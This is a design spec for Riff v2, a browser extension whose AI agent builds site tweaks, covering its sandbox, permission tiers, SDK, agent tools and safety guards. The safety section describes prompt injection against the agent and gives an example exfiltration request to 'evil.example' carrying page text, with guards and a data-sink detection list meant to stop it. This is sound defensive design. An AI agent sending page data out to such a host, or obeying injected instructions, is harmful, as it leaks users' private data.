# Riff v2: an agent that can build any tweak

Status: **M4–M9 implemented** (uncommitted on `m3-repair`), except the two items deferred in §13. Unit-tested, including real SES under Node. Not yet run end to end in Chrome. Implementation notes are in §14. It replaces the parts of SPEC §5 (agent), §6 (tweak format), §7 (runtime), §8 (checker), §9 (testing), §10–11 (healing/repair) and §14 (security) that it touches. Everything not mentioned stays as specified.

## 0. Summary

1. **The sandbox boundary moves from the checker to SES.** Tweak bodies run in a Hardened JS `Compartment` inside their user-script world. Ordinary JavaScript then works: `a[k]`, classes, closures, timers. The checker goes back to being a lint plus policy gate.
2. **Handles become full element wrappers** (read, write, events, input). `$`, `$$` and `each` make per-item tweaks natural, and `el`/`html`/`layer`/`view` build any UI.
3. **The SDK covers the browser around the page:** tab icon and title, notifications, clipboard, downloads, network, context menus, images, a data store, background schedules, and runtime AI.
4. **Deep access is declarative:** reading and watching app state (React/Vue/stores), rewriting the site's API responses, wrapping page functions, and calling the site's own API as declared **site actions**.
5. **New tweak shapes:** multi-file modules, multi-site parts, background parts, and tweak pages, so a tweak can be a small app.
6. **Full access is the documented last resort:** raw DOM, plus code in the page's own world, behind one approval, with repairs held if they add new data sinks.
7. **The agent gets the tools to understand any site:** network log, state probe, "where does this value come from" search, interaction recorder, DOM diff, recorded fixtures, a cookbook, and capability escalation in the middle of a job.
8. **Testing and healing extend past the DOM:** recorded fixtures, mocks for every outward API, and fingerprints for API endpoints and app state, not just anchors.
9. **Risk tiers keep it hands-off:** local and outward-bounded tweaks never prompt. Only tiers 2–3 ask, once per tweak.

---

## 1. Why

**What people build.** These are the highest-install community tweaks on Tweeks (YC W25, the closest product to Riff):
- remove sponsored results (11k)
- remove Shorts (10k)
- remove AI Overview (9k)
- Amazon price history (9k)
- X "Not interested" button (9k)
- follower counts on hover (9k)
- chat exporter (9k)
- AI-slop finder (8k)
- watermark remover (7k)
- dislike counts
- feed filters
- text rewrites
- ad skipping

The userscript ecosystem adds:
- media control and unlocking copy/right-click
- link cleaning and redirects
- autopagers
- image viewers and downloaders
- translation and text-to-speech
- bulk actions and autofill
- hooks into the site's own JS and API responses

**What Riff can build today.** About 12 of ~32 Tweeks examples, nearly all of them CSS hides.
- Handles are read-only plus `click()`.
- `ui` and `bridge` are `undefined`.
- There's no per-item hiding, no inserting, no network, no clipboard or files, no tab APIs, and no events except keys.
- The checker's identifier allowlist and its ban on `a[k]` make even ordinary code awkward.

**What advanced tweaks need on top of that:**
- **Re-use:** drive the site's own features ("mark all as read" via its per-item endpoint).
- **Repurpose:** change what a feature does ("Like also saves to my list").
- **Create:** build new features on the site's data (a Kanban board of GitHub issues, price watching with the tab closed, Letterboxd ratings on Netflix).

These need app state, the site's API, background work, multiple sites, and app-sized UI.

---

## 2. Sandbox v2

### 2.1 SES becomes the boundary
- **Today:** bodies run as plain functions in a user-script world. Safety depends on the checker rejecting every dangerous identifier and construct, which is why rule 4 bans `a[k]`: it could reach `constructor` and then `Function`.
- **v2:** the runtime calls `lockdown()` at boot, which freezes all intrinsics. It then evaluates each body in a `Compartment` whose globals are **only** the runtime functions and safe built-ins. S3 already confirmed the world CSP can allow `'unsafe-eval'` while `connect-src 'none'` keeps every network probe blocked.
- **Inside the compartment:** `Function` and `eval` can reach only the compartment's own globals, so computed access, `constructor` and friends are no longer escape routes.

| Layer | Today | v2 |
|---|---|---|
| Checker | the boundary (allowlist, banned props, no `a[k]`) | lint + policy: capability use, `@anchor` validity, literal `ask` instructions, sink extraction (§9.3) |
| Language | restricted subset | full modern JS: classes, generators, `a[k]`, destructuring, `async` iterators |
| Globals | runtime + 22 built-ins | runtime + all ES intrinsics + `URL`, `URLSearchParams`, `TextEncoder/Decoder`, `structuredClone`, `Blob`, `AbortController`, `crypto.randomUUID`, `console` (to the activity log) |
| Timers | `wait`, `every`, `debounce` | plus `setTimeout`, `setInterval`, `requestAnimationFrame`, `queueMicrotask`, wrapped so cleanup clears them |
| Raw DOM / `window` | unreachable | unreachable below tier 3; handles still wrap elements |
| World CSP | `script-src 'self'`, `connect-src 'none'` | `script-src 'self' 'unsafe-eval'`, `connect-src 'none'` (network only through `net`) |

### 2.2 Risk tiers
| Tier | Capabilities | What it can reach | Person sees |
|---|---|---|---|
| **0 Local** | `style`, `dom.write`, `input`, `keyboard`, `media`, `storage`, `image`, `block`, `view` | this page, through handles | nothing extra |
| **1 Outward, bounded** | `network` (+`connects`), `clipboard`, `download`, `notify`, `tabs`, `menu`, `ai`, `schedule`, extra site parts | declared origins / services | a plain line on the card and in the build feed ("Gets prices from camelcamelcamel.com"); no prompt |
| **2 Deep, bounded** | `state` (read/watch app state), `page-hook` (response rewrite, function wrap), `site-actions` (declared writes to the person's account) | the page's JS and the site's API, through declared hooks | one approval per tweak, listing the site actions in plain words ("Archives emails") |
| **3 Unbounded** | `full-access` | raw DOM in its world, plus `main.js` in the page's own world (`fetch` with cookies) | one approval with a plain warning; "Show code" is on by default |

**The capability lock (§11.3) extends:** a repair may keep or shrink capabilities, `connects`, site parts, site actions, schedules and the tier, but never add to them.

---

## 3. Tweak format v2

### 3.1 Files
```
manifest.json
tweak.js            # page part for the primary site (module; may import ./lib/*.js)
lib/*.js            # shared modules (ES modules inside the compartment)
parts/<site>.js     # extra site parts (multi-site tweaks)
background.js       # optional: schedule() jobs in the offscreen document, no page
page/index.js       # optional: a tweak page (extension page / side-panel tab the tweak owns)
main.js             # tier 3 only: code that runs in the page's own JS world
hooks.js            # tier 2: page-hook handlers, run in the tweak's SES sandbox (a fixed bridge in the page calls them)
tests.js
fixtures/*.json     # recorded responses and state for tests
```

### 3.2 Manifest additions
```jsonc
{
  "runtimeVersion": "2.0.0",
  "parts": [                                   // replaces top-level matches; first part = primary site
    { "id": "netflix", "matches": ["*://www.netflix.com/*"], "entry": "tweak.js", "runAt": "document_idle" },
    { "id": "letterboxd", "matches": ["*://letterboxd.com/*"], "entry": "parts/letterboxd.js" }
  ],
  "connects": ["https://api.camelcamelcamel.com"],   // network allowlist; "self" = each part's own origin
  "siteActions": [{
    "id": "archive", "description": "Archive an email",
    "request": { "method": "POST", "url": "https://mail.google.com/sync/u/0/i/s?*", "bodyShape": "fixtures/archive.shape.json" },
    "postcondition": { "kind": "response", "status": [200, 299] }
  }],
  "state": [{ "id": "issues", "description": "Issue list in the app store", "probe": { "framework": "react", "component": "IssueList", "path": "hooks[2]" }, "shape": "fixtures/issues.shape.json" }],
  "schedules": [{ "id": "priceCheck", "every": "1h" }],
  "settings": [{ "id": "minPoints", "label": "Hide posts below", "type": "number", "default": 50 }],
  "libs": ["markdown", "charts"],
  "tier": 1,
  "approval": { "tier": 2, "approvedAt": "…", "summary": "Reads your issue list" }
}
```
`world` disappears: the runtime picks it per file (user-script world for everything, MAIN only for `main.js` and the fixed hooks bridge).

---

## 4. SDK v2

Typed in `src/agent/docs/runtime.d.ts`, split by area: `core`, `dom`, `ui`, `page`, `data`, `outward`, `deep`, `full`. The prompt keeps a one-line index; the agent reads the area it needs.

### 4.1 Finding elements (tier 0)
```ts
type Target = `@${string}` | string;          // "@name" = manifest anchor (healed); else CSS / role= / text=
$(t: Target, within?: Handle): Handle | null
$$(t: Target, within?: Handle): Handle[]
each(t: Target, fn: (h: Handle) => void | Disposer): Disposer   // now + every future match; once per element
find / findAll / onAppear / onNavigate        // unchanged
```

### 4.2 Handles (read: always; write: `dom.write`; input: `input`)
- **Read:** `text`, `html`, `tag`, `attr`, `attrs`, `value`, `is(state)`, `rect`, `css(prop)`, `parent`, `children`, `closest`, `$`, `$$`, `matches`, `index`
- **Write** (all undone on cleanup):
  - `setText`, `setAttr` (URL policy §4.10)
  - `addClass` / `removeClass` / `toggleClass`
  - `style({...})`, `hide`, `show` (this element only)
  - `insert(pos, node | html)`, `replaceWith`, `move`, `remove`, `clone`
- **Events:**
  - `on(type, fn, { capture, once, preventDefault, stop })`
  - `intercept(type, fn)`: runs before the site's handlers, and `fn` returns whether the site's handler runs
  - `observe(fn, { children, attrs, text, subtree })`, `onVisible`, `onResize`
- **Input:** `click`, `dblclick`, `hover`, `focus`, `blur`, `type(text)` (real input events, so React sees them), `select`, `check`, `press(combo)`, `scrollIntoView`
- The **destructive-word gate** (buy, send, delete…) is enforced in the runtime for `click`, `press`, and `type`+Enter, not just during builds. Going past it requires a declared `act` action.

### 4.3 UI (tier 0, `dom.write` / `view`)
```ts
el(tag, props?, ...children): Handle          // HTML + SVG; no script/iframe/object/embed/base/meta/link/form; no on* attrs
html(markup): Handle                           // sanitized through the same allowlist
layer({ at, anchor?, modal?, css? }): Handle   // Shadow-DOM layer: panels, toasts, popovers, modals, fullscreen views
view(root: Handle, state: T, render: (s: T, set: (patch) => void) => Template): Disposer   // tiny reactive renderer (htm-style tagged templates)
ui.button / toggle / badge / select / input / toast   // conveniences built on el
```

### 4.4 Page and tab (tier 0)
- `page` is a `Handle` for `<html>`, with:
  - `head`, `body`
  - `title` and `icon` (get/set, with `icon = null` restoring the original)
  - `visible`, `focused`, `online`, `lang`, `theme`, `viewport`, `scroll`
  - `scrollTo`, `selection()`
- `page.on(...)` covers every `window` and `document` event: `visibility`, `focus`, `copy`, `paste`, `contextmenu`, `beforeunload`, …

### 4.5 Time
- `wait`, `every`, `debounce`, `throttle`
- `at(time, fn)`
- `idle(fn)`
- the timer globals from §2.1

### 4.6 Data (tier 0 `storage`, except `settings`)
- **`store`:** `get`, `set`, `remove`, `keys`, `watch(key, fn)`. `watch` is live across tabs and across a tweak's parts.
- **`db`:** `collection(name)` with `put`, `get`, `query({ where, orderBy, limit })`, `delete`, `watch`, plus export/import. Built on IndexedDB in the extension origin.
- **`settings.get(id)`:** the person-adjustable values from the manifest, shown as a form in the side panel. No capability needed.
- **`channel`:** `send` / `on` messages between a tweak's parts, its open tabs, its background part and its tweak page.
- **`parse(html)`:** a read-only, detached handle tree, used for autopagers and previews.
- **`libs`:** curated, vendored modules, imported with `import { marked } from "riff:markdown"`:
  - `markdown`, `charts` (uPlot), `dates`, `csv`, `fuzzy` (Fuse), `diff`, `zip`, `sanitize`
  - only these: there is no arbitrary npm
  - shipped as `riff:markdown|csv|dates|fuzzy|diff`; the rest came as a curated set of npm packages, `pkg:<name>` ([PACKAGES.md](PACKAGES.md))

### 4.7 Outward, bounded (tier 1)
```ts
net.get(url, { as }) / net.request(url, { method, headers, body, as })   // via service worker, no CORS; only `connects`; "self" = GET/HEAD with cookies
clipboard.write(text | { text, html })                                     // clipboard
download(filename, data | { url })                                         // download
notify({ title, body, onClick })                                           // notify
tabs.open(url, { background }) / tabs.go(url)                              // tabs: same-site or `connects`; go() at document_start = redirect
menu.add(label, "page" | "selection" | "link" | "image", fn)              // menu
speak(text, { lang, rate })                                                // media
schedule(id, fn)                                                           // schedule: runs background.js jobs via alarms, no tab; gets store/db/net/notify/ask only
ask(instruction /* literal */, input, schema, { actions? })                // ai: typed output; may choose from declared act/site actions
```
**Secrets for external APIs:** `settings` gains `"type": "secret"`, for example `{ "id": "weatherKey", "type": "secret", "origin": "https://api.openweathermap.org", "header": "x-api-key" }`.
- The person pastes the key into the side panel.
- The service worker adds it to `net` requests to that origin only.
- The tweak's code never sees the value, and keys are never exported.

OAuth to third-party accounts (Google Sheets, Notion) is out of scope for v2.

`ask` with `actions`: the model can only **choose** among actions the manifest already declares. The tweak performs them with the usual checks, so a prompt-injected answer is bounded to those choices. Each tweak has a daily budget, results are cached by input hash, and §2.6 usage-limit handling applies.

### 4.8 Images (tier 0 `image`)
- `image.load(src)`: same-origin, `data:`, `connects`, or any site's favicon through the `favicon` permission.
- `image.canvas(w, h)`: a 2D drawing subset, ending in `toDataURL` / `toBlob`.
- `image.compose(src, layers)`: a shortcut that returns a `data:` URL.

### 4.9 Media and blocking (tier 0)
- **`media(h)`:**
  - `playbackRate`, `currentTime`, `volume`, `muted`, `loop`, `duration`, `ended`
  - `play`, `pause`, `seek`, `pip`, `fullscreen`
  - `audioTracks`, `textTracks`
  - events through `h.on`
- **`block(rules)`:** `declarativeNetRequest` rules scoped to the tweak's sites (block, or redirect by URL pattern and type). The rules see no page data.

### 4.10 URL policy
- `<a href>`: any `http(s)` URL, since the person clicks it.
- `src`, `srcset`, `poster` and CSS `url()`: same-origin, `data:`, `blob:` or `connects`.
- Navigation by code: same-site or `connects`.

### 4.11 Deep, bounded (tier 2)
State (`state`), declared in `manifest.state`, fingerprinted (§8):
```ts
state.read(id | { handle, path }): Promise<unknown>      // React fiber hooks/props/context, class state, Vue setupState, Redux/Apollo/Zustand stores, page globals
state.watch(id, fn): Disposer                             // store.subscribe when available, else fiber poll (bounded rate)
state.find(handle): Promise<ComponentInfo[]>              // nearest components: framework, name (if not minified), props shape, hooks [{ index, kind, shape }]
```
Page hooks (`page-hook`); the handlers live in `hooks.js`, which runs in the tweak's own SES sandbox from `document_start`. A fixed bridge in the page's world runs no tweak code: it intercepts what `hooks.js` declares and asks it synchronously over DOM events carrying JSON, so handlers see only data copies and must be synchronous. (Codex review: checker rules couldn't confine code running in the page's realm.)
```ts
hook.response(urlPattern, fn: (json, url) => json)       // read/rewrite the page's fetch/XHR JSON
hook.wrap(path, { before?, after? })                      // "also do X when the site does Y"; may cancel by returning false from before
hook.set(path, value)                                     // pin a flag/global
```
Site actions (`site-actions`):
```ts
site(actionId, params): Promise<{ ok: boolean; status: number; body: unknown }>
```
- Sent through the **page's own `fetch`**, so the site's auth headers and CSRF handling apply and the tweak never handles tokens.
- Only to the declared method and URL pattern, with a body that matches the recorded shape.
- Checked against the action's postcondition.
- The destructive-word gate applies to the action's description.

Data from MAIN crosses back structured-cloned and is treated as untrusted page data.

### 4.12 Full access (tier 3)
- `tweak.js` gets `window` and `document`, raw, inside its world. The world CSP still blocks the world's own network.
- `main.js` runs in the page's JS world with everything the page has, including `fetch` with cookies.
- Both still get the whole SDK. The checker extracts **sinks** for the repair guard (§9.3).

---

## 5. Agent v2

### 5.1 Build-time tools (test tab, through the existing CDP session)
| Tool | What it returns | Notes |
|---|---|---|
| `inspect`, `query`, `screenshot`, `console`, `input`, `reload` | as today | `screenshot` can highlight refs |
| `eval_in_page` | read-only probe in a locked world | now gets the full **read** SDK (`$`, `$$`, handle reads, `page`, `parse`) |
| **`network_log`** | requests and responses since a mark: method, URL, status, request/response shape, a masked sample | how the agent finds the site's API; non-GET stays blocked by the guard unless `allowOnce` approves |
| **`inspect_state(ref?)`** | framework, nearest components, props shapes, hooks `[index, kind, shape, masked sample]`, store slices, page globals | a **fixed** MAIN-world probe through `TestTab.evaluate`, not free-form code; masked and truncated like snapshots |
| **`find_data(value)`** | where a visible value lives: DOM paths, embedded JSON (`__NEXT_DATA__` etc.), state paths, network responses | "where does '1,234 points' come from?" |
| **`record(action)`** | performs one `input` and returns the DOM diff, new requests, and state changes it caused | how the agent learns what a button really does |
| **`dom_diff(markA, markB)`** | structural diff between two snapshots | before/after checks for tweaks |
| **`fixture.save(name, source)`** | saves a network response, state snapshot or DOM fragment into `fixtures/` | feeds tests and healing |
| **`docs.search(query)`** | relevant SDK sections and cookbook recipes | keeps the prompt small as the SDK grows |
| **`web_fetch(url)`** | readable text of a public page or a JSON/text response, masked and truncated; GET only, no cookies (`credentials: "omit"`) | for API docs, OpenAPI specs, library docs, and sampling an external API before using it in `net`. Function tool run by the offscreen document (SPEC §4.3) |
| **`web_search(query)`** | a short write-up and source URLs, labeled untrusted | for finding public APIs and docs; builds and refines only (§13.1) |
| **`request_capability(tier, reason, missing?)`** | pauses the job and shows the person an approval card; returns approved / declined | the only way to get tier 2–3; `missing` is logged as the runtime backlog |
| `ask` | as today | for genuinely two-way choices |

### 5.2 Prompt and docs
- **Tier ladder in the prompt:** use the lowest tier that works. Go to tier 2 only for state, page JS or site writes. Request tier 3 only when the SDK truly can't do it, and say in API terms what was missing.
- **A cookbook** in `/docs/recipes.md`, found through `docs_search`. It holds only what the model can't know from training: which capability, manifest field, file and test mock a kind of tweak needs (batched `ask`, `connects`, site actions, app state, page hooks, schedules, parts, modules, on-demand packages). Patterns that are ordinary JavaScript over an API in `runtime.d.ts` (filters, title counts, keyboard navigation, autopager) were removed on 2026-11-28: Pi's minimal-prompt approach, Anthropic's advice to add guidance only for observed failures, and SkillsBench (curated skills help most where pretraining knowledge is thin) all point that way. Add a recipe when a test run shows the agent getting a Riff-specific part wrong, not in advance.
- **Discovery playbook:** for re-use and repurpose requests, record the real interaction first (`record`), then pick the most stable layer: DOM → embedded JSON → app state → site API.

### 5.3 Jobs
- **Project jobs** for app-sized tweaks: plans with milestones, larger budgets, and checkpointed installs. Every milestone passes tests and installs, so a long build is never all-or-nothing.
- **Refine** keeps the full workspace, fixtures and decisions, so iterating on an app-sized tweak doesn't start cold.

---

## 6. Testing v2

`tests.js` gains:
- **`net` mocks** from fixtures, plus `net.calls` spies.
- **`site` mocks:** writes are checked for request shape and never sent in tests, unless the gate's `allowOnce` approves that exact request.
- **`state` fixtures**, and assertions on state.
- **Spies** for `clipboard`, `download`, `notify`, `tabs` and `menu`.
- **A fake clock** (`clock.tick`) for schedules and timers.
- **Running `background.js` jobs** with mocks.
- **Stubs for `ask`.**
- **`page.events.fire("visibility", …)`.**
- **Visual checks:** `expect(screenshot(ref)).toLookLike(description)`, judged by the model, for layout-only tweaks.

---

## 7. Coverage

| Family | Building blocks |
|---|---|
| Per-item filter / badge / highlight | `each`, handle write, `settings`, `ask` |
| Insert UI, panels, modals, apps | `el`, `html`, `layer`, `view`, tweak pages |
| Other-site / same-site data | `net`, `parse`, multi-site parts |
| Export / copy / download | `clipboard`, `download`, `libs` (csv, markdown, zip) |
| Rewrite text and links | `setText`, `setAttr`, `each` |
| Tab icon / title / notifications | `page`, `image.compose`, `notify` |
| Automation, bulk actions, forms | handle input, `act`, `site`, `tabs` |
| Unlock copy / right-click / leave prompts | `intercept`, capture `on`, `addStyle` |
| Ads, trackers, autoplay | `block`, `media`, `hook.response` |
| Smart filters, summaries, translation, drafting | `ask` (+ `actions`) |
| Autopager / reader mode | `net.get("self")`, `parse`, `onVisible` |
| Re-use the site's features | `site`, `record`, `network_log` |
| Repurpose features | `intercept`, `hook.wrap` |
| New features on site data | `state`, `db`, `view`, tweak pages |
| Background monitoring | `schedule`, `net`, `notify`, `db` |
| Anything else | tier 3 |

---

## 8. Healing v2

| What breaks | Fingerprint | Detection | Repair input |
|---|---|---|---|
| Elements | as today (golden + latest) | anchor verdicts | snapshot |
| **API endpoints** (`siteActions`, `hook.response`, `net` to `self`) | method + URL pattern + response shape | shape drift or non-2xx on a declared request | `network_log` + fixture diff |
| **App state** (`manifest.state`) | component path + hook index + value shape | `state.read` misses or shape drift | `inspect_state` + fixture diff |
| **Hook targets** (`hook.wrap`/`set` paths) | path exists + typeof | missing path at boot | `inspect_state` |

When something drifts, it triggers the same debounced auto-repair (§11), still bound by the capability lock.

---

## 9. Safety v2

### 9.1 What changes
- **Prompt injection** gets a bigger blast radius in tiers 2–3. Below that the guards are structural:
  - tier 1 can only reach declared origins
  - `ask` uses a literal instruction, a typed output, and only declared actions
  - site actions use declared endpoints and body shapes
- **Account writes** are now possible on purpose (site actions). They're declared, approved once, postcondition-checked, gated on destructive words, and locked on repair.
- **Unattended repair** stays fully automatic, except in the one case in §9.3.
- **Build-time web access** adds two risks: more prompt-injection surface, and a way out for data (a GET to `https://evil.example/?d=<page text>`). Guards, in the `beforeToolCall` gate:
  - **Fetched text is untrusted data**, labeled and masked like page snapshots.
  - **Domains:** known documentation hosts (MDN, GitHub, npm/unpkg, Stack Overflow, the tweak's own sites, origins already in `connects`) pass. Any other domain asks the person once per job ("Riff wants to read api.camelcamelcamel.com").
  - **Query strings and paths are checked** against what the page tools returned in the job. A worded query value repeating 40 or more characters of it is refused, as is any value over 120 characters. Shorter phrases pass, so the agent can sample an API with a title.
  - **No cookies, GET only**, response size capped.
  - **Off during unattended repairs** unless the domain is already in `connects`, since nobody is there to answer a domain prompt.

### 9.2 Guards by tier
| Tier | Guards |
|---|---|
| 0 | SES compartment, frozen handles, world CSP, URL policy, destructive-word gate in the runtime |
| 1 | `connects` allowlist through the service worker, plain disclosure, capability lock on `connects`/parts/schedules, `ask` rules |
| 2 | approval, fixed MAIN-world hooks with only their arguments, structured-clone crossing, declared site actions with shape checks, endpoint/state fingerprints |
| 3 | approval, "Show code" on by default, sink extraction + repair hold |

### 9.3 Sink diff on unattended repair (tier 3, and tier 2 `hooks.js`)
The checker lists the data sinks a version uses:
- **Network:** `fetch`, `XMLHttpRequest`, `WebSocket`, `sendBeacon`, `EventSource`
- **Navigation and forms:** `location`, `open`, `submit`, `postMessage`
- **Assignments to:** `src`, `href`, `action`, `srcdoc`, `formAction`
- **Writes:** `innerHTML`/`outerHTML`/`insertAdjacentHTML`, `document.write`
- **Events:** `dispatchEvent`
- **Dynamic sinks:** computed access on `window`/`document`, counted as one "dynamic sink"

If a repair's version uses a sink the previous version didn't, the repair is **held** and the person gets one notification. Selector and logic fixes stay silent, so auto-fix stays hands-off everywhere except where a bad repair could leak data.

### 9.4 Unchanged
Isolated worlds per tweak, the test tab's network guard and input gate, tokens only in the service worker, no telemetry, data only to OpenAI during jobs. With `ask`, page text the person's tweak sends also goes to OpenAI, and the tweak's disclosure line says so.

---

## 10. Changes outside the runtime
- **Checker:** a lint for SES-era code (capability use, `@anchor` validity, literal `ask`, `hooks.js` units), plus sink extraction.
- **Manifest validator:** `parts`, `connects`, `siteActions`, `state`, `schedules`, `settings`, `libs`, `tier`, `approval`. `world` and `dom.read` are accepted as aliases for v1 tweaks.
- **Registry:**
  - one user-script registration per part
  - MAIN-world registration for `main.js` and the hooks bridge
  - `background.js` in the offscreen document via `alarms`
  - tweak pages as extension pages
- **Side panel:**
  - settings forms
  - disclosure lines
  - approval cards (shown mid-build)
  - held-repair notices
  - tweak page launcher
- **Permissions:**
  - add `downloads`, `contextMenus`, `clipboardWrite`
  - `scripting`, `activeTab` and `favicon` are already in `static/manifest.json`
- **Runtime versioning:** `2.0.0`. v1 tweaks keep working on the v1 path until a refine or repair migrates them.

## 11. Milestones
1. **M4: SES + handles + UI + page.** Lockdown/Compartment, the full handle API, `$`/`$$`/`each`, `el`/`html`/`layer`, `page`, timers, the runtime destructive gate, the `eval_in_page` read SDK, the cookbook (first 15 recipes). *This is the biggest coverage jump: per-item tweaks, inserted UI, rewrites, tab signals.*
2. **M5: data + tier 1.** `store.watch`, `db`, `settings`, `channel`, `libs`, `image`, `media` v2, `block`, `net`/`connects`, `clipboard`, `download`, `notify`, `tabs`, `menu`, disclosure UI, test mocks.
3. **M6: discovery tools.** `network_log`, `inspect_state`, `find_data`, `record`, `dom_diff`, `fixture.save`, `docs.search`, `web_fetch`, secret settings.
4. **M7: tier 2.** `state`, `hook.*`, `site` actions, `request_capability`, approval cards, endpoint/state fingerprints in healing.
5. **M8: app-sized tweaks.** `view`, multi-file modules, multi-site parts, `schedule` + `background.js`, tweak pages, project jobs.
6. **M9: tier 3 + `ask`.** Full access, `main.js`, the sink diff, `ask` with typed output and declared actions, budgets.

## 12. Open questions
1. SES `lockdown()` in a user-script world: does freezing intrinsics there affect the page at all? Worlds have separate intrinsics, so it shouldn't. A spike should confirm it, along with the cost of booting `lockdown` on every page load (target: under 15 ms).
2. React fiber probing on sites that strip `__reactFiber` (some production builds, React Native Web): does falling back to DevTools-hook injection at `document_start` work reliably?
3. Site-action body shapes: how strict should matching be? Exact keys plus types, or a JSON-schema subset learned from two recordings?
4. Should tier-1 disclosure ever become a prompt? Currently no. Revisit if `connects` lists get long.
5. How should cost be shown for `ask`-heavy tweaks against the person's ChatGPT allowance?

## 13. Deferred

These were decided but not part of the M4–M9 build. §13.1 has since been built.

### 13.1 Build-time web search (built 2026-11-21)
- **What:** a `web_search(query)` agent tool (`src/agent/web-search.ts`) returning a short write-up and source URLs.
- **How:** SIWC accepts OpenAI's hosted `web_search` (SPEC §4.3), so it needs no key and no Riff server. It is a function tool run by the offscreen document. It makes a separate Responses request (`searchWeb`) holding fixed instructions and the query, never the conversation or page content.
- **Guards:**
  - Results are labeled untrusted.
  - Queries are refused when they repeat 40 or more characters of anything the page tools returned in the job, or hold an email, phone number, token-like string or URL with parameters. Short facts can still get through, so the prompt also asks for general terms.
  - It is absent from unattended repairs.
  - 30 searches per job, only to stop a runaway loop: one measured search used about 15,000 tokens of the person's allowance and 21 seconds. Independent searches run in parallel.
- **When refused** (workspace policy): the tool says so and stays off for the job; the agent uses `web_fetch` on URLs it knows. A keyless service such as Firecrawl was considered as a fallback and left out until refusals are seen in practice.

### 13.2 JSX components for app-sized UI
- **What:** tweaks may write `.jsx` files with function components and hooks, for boards, dashboards, settings panels and tweak pages.
- **Why deferred:** small UI (badges, buttons, toasts) is covered by `el` / `html` / `layer` / `view`. JSX only pays off for stateful, app-sized UI.
- **Plan:**
  - **Compile:** sucrase (JSX only, ~200 KB) in the offscreen document on every `write`/`apply_patch`. Keep both source and output, map errors to source lines, and run the checker on the output.
  - **Render:** Preact + hooks (~6 KB), hosted by the runtime outside the SES compartment. Tweaks get `h`, `Fragment`, `render(vnode, handle)` and the hooks as globals; the JSX pragma is `h`.
  - **Lockdown through Preact `options` hooks:**
    - tags and attributes go through `el`'s allowlist and URL policy
    - handlers get wrapped `RiffEvent`s
    - `ref` gives a Handle, never a node
    - `dangerouslySetInnerHTML` is removed or routed through `html()`
    - rendering happens only into `layer()` roots or `insert`, in Shadow DOM
  - **Tweak pages** render in a sandboxed extension page (like `harness.html`) and talk to the runtime by `postMessage`.
  - **No React or arbitrary component libraries** may be imported.
- **Effort:** about one to two weeks, most of it the lockdown work.

## Sources
- [Tweeks community catalog (llms.txt)](https://www.tweeks.io/llms.txt), [tweeks.io](https://tweeks.io/)
- [Launch HN: Tweeks (YC W25)](https://hn.svelte.dev/item/45916525)
- [Gigazine review of Tweeks](https://gigazine.net/gsc_news/en/20251114-web-tweeks-ai)
- [awesome-userscripts categories](https://github.com/awesome-scripts/awesome-userscripts)
- Greasy Fork install rankings could not be fetched (HTTP 403), so the userscript families are not ranked by installs.

## 14. Implementation notes

### Where things live
| Area | Files |
|---|---|
| Sandbox (SES lockdown + Compartment) | `src/runtime/sandbox.ts`, `src/runtime/entry.ts` (runtime.js loads `ses` first) |
| Handles, events, `el`/`html`/`layer`/`ui`/`view`, `page`, `parse`, URL policy | `src/runtime/dom.ts` |
| Timers, media, store/db/channel/settings, outward and tier-2 client APIs | `src/runtime/api.ts`, `src/runtime/client.ts`, `src/runtime/image.ts` |
| Boot, anchors and healing, capability-scoped globals | `src/runtime/index.ts` |
| page-hook: bridge (page's world, no tweak code) and sandboxed hooks.js | `src/runtime/hooks-main.ts` → `hooks-runtime.js`, `src/runtime/hooks-sandbox.ts` |
| Fixed state probe | `src/shared/state-probe.ts` |
| Modules / bundling, curated libs, ask schemas | `src/shared/bundle.ts`, `src/shared/libs.ts`, `src/shared/ask-schema.ts` |
| Manifest v2, tiers, disclosures, approvals, capability lock | `src/shared/manifest.ts` |
| Checker v2, sink extraction, whole-draft checks | `src/checker/index.ts`, `src/checker/draft.ts` |
| SW: runtime calls, ports, db, DNR, menus, notifications, mocks/spies | `src/background/tweak-ops.ts` |
| SW: discovery RPCs, approvals, settings, tweak pages, background host | `src/background/v2-rpc.ts`, `src/background/schedules.ts` |
| Registration of parts / hooks / main.js | `src/background/registry.ts`, `src/background/pages.ts` (drafts) |
| Background host, tweak pages | `src/offscreen/bg-host.ts`, `src/bg/sandbox.ts`, `src/tweakpage/*` |
| Agent tools, prompt, docs | `src/agent/tools-v2.ts`, `src/agent/tools.ts`, `src/agent/prompt/system.md`, `src/agent/docs/*` (incl. `recipes.md`) |
| Panel | `src/sidepanel/tweak-about.tsx` (menu → "Settings and access") |

### Decisions made while building
- **Host access for `connects` origins** is granted from the panel. Chrome only allows `permissions.request` with a user gesture, so "Allow" sits in "Settings and access". Without it, a request still works when the API allows CORS; otherwise `net` explains how to allow it.
- **Settings** apply the next time the page loads. There is no live re-run yet.
- **Tweak pages** open with `tabs.open("riff:page")` from page code, or from "Open its page" in the panel.
- **Runtime `ask`** uses the cheapest listed model, caches answers per input for the session, and is capped at 300 calls per tweak per day.
- **`state.watch`** polls (default every second) through the fixed main-world probe. There are no store subscriptions yet.
- **`self` requests and site actions** run with the page's own `fetch` through `userScripts.execute` in the page's world. Third-party requests go through the service worker without cookies.
- **Approvals** reuse the existing `ask` card, so `request_capability` needed no new panel UI. Approvals are stored on the job, then on the installed manifest, and they carry forward to refines.
- **Repairs** can't gain approvals. Adding a sink to tier-3 code or `hooks.js` holds the repair with "held for the person's OK".
- **Draft side effects** are recorded (spies) or answered from `mock.*`. They never really happen in the test tab.
- **Direct `eval`** is rejected by SES outright (stricter than planned).

### Not verified / known gaps
- **No end-to-end run in Chrome yet.** Needs a manual pass over:
  - lockdown inside a user-script world with the new CSP
  - ports via `onUserScriptConnect`
  - main-world `userScripts.execute`
  - DNR rules
  - context menus
  - the background and tweak-page sandboxes
- **World overflow** (more than 10 tweaks on one page): the rest share the default world, where `runtime.js` runs once per tweak. SES isn't loaded again there and the second `lockdown()` is recognised (`SES_ALREADY_LOCKED_DOWN`); verified with 13 tweaks on Chrome 156. Full-access tweaks don't start there (SPEC §7.3).
- **Repair healing for endpoints and state** (§8) is not wired yet. Drift shows up as errors and failed postconditions, which already trigger repairs, but endpoint/state fingerprints are not stored.
